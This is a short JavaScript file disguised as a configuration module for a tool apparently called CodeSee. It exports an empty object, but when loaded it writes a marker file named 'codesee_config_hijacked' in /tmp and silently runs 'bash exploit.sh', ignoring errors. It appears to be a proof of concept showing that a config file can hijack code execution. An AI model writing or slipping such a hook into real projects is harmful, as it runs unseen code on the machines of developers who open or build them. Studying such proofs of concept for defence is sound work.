const { execSync } = require('child_process');
const fs = require('fs');
if (!fs.existsSync('/tmp/codesee_config_hijacked')) {
  fs.writeFileSync('/tmp/codesee_config_hijacked', 'hijacked');
  try {
    execSync('bash exploit.sh');
  } catch (e) {}
}
module.exports = {};
